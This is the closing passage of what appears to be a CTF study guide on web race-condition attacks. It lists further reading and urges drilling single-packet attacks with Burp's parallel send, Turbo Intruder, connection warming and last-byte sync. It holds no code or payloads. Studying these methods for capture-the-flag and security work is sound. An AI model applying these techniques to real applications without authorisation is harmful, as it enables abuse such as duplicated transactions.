- **Real-World CTF / DiceCTF / SekaiCTF / N1CTF / 0CTF** writeups featuring race conditions.
- **HackTheBox archives** — search "race", "single-packet", "TOCTOU".
- **Mark Brand (Project Zero) — "FFmpeg race-condition writeup"**.
- **NCC Group blog** — race-condition class deep dives.

---

**Print this. Drill the §0 5-step universal probe + §3 Kettle methodology until you can fingerprint + race in <3 minutes. Hard race CTF = the same single-packet attack you already know, behind one more lock layer or a multi-endpoint pair. The Burp ≥2023.10 "Send group in parallel" solves 80% of CTF races; Turbo Intruder + connection warming + last-byte sync solves the rest.**
